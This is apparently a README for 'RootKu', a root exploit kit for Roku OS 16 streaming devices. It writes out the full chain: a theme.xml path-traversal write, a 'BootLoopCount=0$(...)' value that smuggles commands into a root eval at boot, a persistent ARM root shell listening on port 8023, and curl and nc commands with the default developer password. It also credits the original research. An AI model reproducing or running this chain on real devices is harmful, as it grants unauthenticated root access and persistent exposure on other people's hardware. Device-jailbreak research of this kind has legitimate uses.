# RootKu — root shell on Roku OS 16

A reproducible root exploit for Roku OS 16 (tested on the Roku Express 3930X,
16.0.4 and 16.1.4). It sideloads a dev channel that abuses a theme path-traversal
write to place a payload in `/nvram/bootloop_recovery.cfg`; the boot script
`safe_mode_util.sh` then `eval`s that value as uid 0 and starts a root shell on
TCP **8023**.

> Research / your own device only.

## Chain

```
dev channel (manifest theme=pkg:/theme.xml)
  theme.xml: <bitmap name="../../../../../../nvram/././././././././bootloop_recovery.cfg">
               <hdurl>pkg:/assets/second</hdurl></bitmap>
  theme loader path traversal  -> copies pkg:/assets/second to /nvram/bootloop_recovery.cfg
  reboot (POST /plugin_swup mysubmit=Reboot, inside the ~25-60 s rewrite window)
  /etc/autostart -> launch_app.sh -> safe_mode_util.sh -> params()
      val=$(sed -n "s/^$1=//p" $CONFIG_FILE); eval "$1=$val"     # uid 0
  payload line: BootLoopCount=0$( ... root commands ... )
  -> base64-decodes a 1.2 KB freestanding ARM shell server to /tmp (exec tmpfs)
     and starts it on :8023 (/bin/sh -i per connection, uid 0)
  -> keepalive loop restores the cfg each time the OS rewrites it
```

Why a custom shell server: Roku's busybox marks `telnet telnetd tftp wget vi` as
"not authorized" even for uid 0, so `busybox telnetd` payloads exit silently.

Note: the malformed Home icon (`HomeUIcrash.bmp`) included as the channel icon
is **not necessary** — this kit does not use the icon crash to reboot. The
reboot is the `/plugin_swup` `mysubmit=Reboot` POST below. (The original RootKu
research triggered the reboot by crashing the Home UI with a malformed icon.)

## Requirements

- Roku on OS 16 with **developer mode enabled**. On the physical remote:
  `Home Home Home Up Up Right Left Right Left Right`
  Check: `curl -s http://<ip>:8060/query/device-info | grep developer-enabled`
- The dev-installer password you set when enabling developer mode (default `123456`).
- Host with `python3` + `curl`.

## Run

```sh
python3 rootku.py <device-ip> --persist
# install -> launch -> 4 s theme-write delay -> swup reboot -> wait for :8023 -> persist
nc <device-ip> 8023          # /bin #   uid=0(root)
```

`--persist` writes the keepalive payload back through the root shell so the shell
returns after every reboot. If your installer password is not `123456`, pass
`--pass <pw>`. If the reboot misses the theme-write window, bump `build_version=0`
in `src/manifest`, rebuild with `sh src/build_rootku.sh` (needs `zig`; prebuilt
binaries are included) and run again.

Manual equivalent (what the driver does):

```sh
curl --digest -u rokudev:123456 \
     -F 'archive=@rootku.zip' -F 'mysubmit=Install' \
     http://<ip>:80/plugin_install
curl -X POST http://<ip>:8060/launch/dev
# confirm: curl -s http://<ip>:8060/query/active-app   ->  RootKu
sleep 4
curl --digest -u rokudev:123456 -X POST -F 'mysubmit=Reboot' \
     http://<ip>:80/plugin_swup
nc <ip> 8023
```

## Files

| path | what |
|---|---|
| `rootku.zip` | the exploit channel package — 2,466 B, md5 `b343a7dd29f281239964c5905171167a` |
| `rootku.py` | one-shot driver (`--persist` reads `assets/second` from the zip if no `src/` beside it) |
| `src/manifest`, `src/theme.xml` | channel manifest and the traversal write |
| `src/assets/second` | boot payload (base64 of `rs` + keepalive), written to `/nvram/bootloop_recovery.cfg` |
| `src/assets/HomeUIcrash.bmp` | malformed 63x3 BMP (4bpp header + RLE8) — channel icon only, **not required**: the reboot is the `/plugin_swup` POST |
| `src/rs.c`, `src/rs` | freestanding static ARM shell server, 1,172 B, md5 `9988449c84d62be30c67d223fb1847f3` |
| `src/build_rootku.sh` | rebuild `rs` + regenerate `assets/second` + `rootku.zip` |
| `REFERENCE.md` | technical reference: bug details, payload, race window, limitations |

## Tested on

| device | OS / build | result |
|---|---|---|
| Roku Express 3930X | 16.0.4.853 (AEH.04E00853A) | theme write confirmed |
| Roku Express 3930X | 16.1.4 / 1227 (AEH.14E01227A) | full chain + keepalive + root shell on :8023 verified |
| Roku Express 3930X | 16.1.4 (AEH.14E01234A) | post-OTA: dev mode is cleared by the update; re-enable it and re-run the chain |

## Credits

**The RootKu proof of concept and its vulnerability chain are the work of
[Garbagebuild](https://garbagebuild.github.io/rootku.html)** — "RootKu: how I
got root on Roku OS 16" (<https://garbagebuild.github.io/rootku.html>, GitHub
[@Garbagebuild](https://github.com/Garbagebuild)), originally tested on a Roku
Streaming Stick+ 3830S2, OS 16.0.4 build 853.

Everything that makes this exploit work comes from that research:

- the `theme=pkg:/theme.xml` channel manifest trick and the
  `<bitmap name="../../../../../../nvram/...">` XML path-traversal write
  (six `../` to leave the theme cache; `./` spelling to avoid cache reuse);
- the `/bin/safe_mode_util.sh` `eval` of `/nvram/bootloop_recovery.cfg` as
  uid 0 and the `BootLoopCount=0$(...)` payload shape;
- the ~25–40 s recovery-config rewrite window and the reboot-inside-the-window
  race;
- the malformed 63×3 BMP Home icon (4 bpp header + RLE8) that reaches the
  FreeImage path and makes the Home UI recovery reboot the device;
- the self-contained channel package that removes the developer package and
  serves a static ARM shell server on port 8023.

Prior art credited by that article and relevant here:

- **RootMyRoku** (llamasoft) — <https://github.com/llamasoft/RootMyRoku> —
  persistent root on Roku OS 9.4 (Realtek Wi-Fi); origin of the port-8023 root
  telnet convention and the `/nvram` boot-file → root approach.
- **Ammar Askar** — "Hacking a Roku TV to Control Lights" —
  <https://blog.ammaraskar.com/roku-tv-philips-hues/> — earlier Roku
  path-traversal file read through URL handling.
- **Exploitee.rs / GTVHacker** and the Internet Archive Roku OS 9.4 disk image
  (<https://archive.org/details/roku_disk_image>) that made the static analysis
  of the chain possible.
- **ECP2** (st4rburn) — <https://github.com/st4rburn/ECP2> — ECP2 notes.

Additions made in this repo (not in the original write-up):

- port/validation on the Roku Express 3930X, OS 16.0.4.853 and 16.1.4
  (`AEH.14E01227A`);
- a freestanding static ARM shell server (`rs`, 1,172 B, raw EABI syscalls, no
  libc);
- the cfg keepalive loop for reboot-safe persistence;
- `rootku.py` one-shot driver.
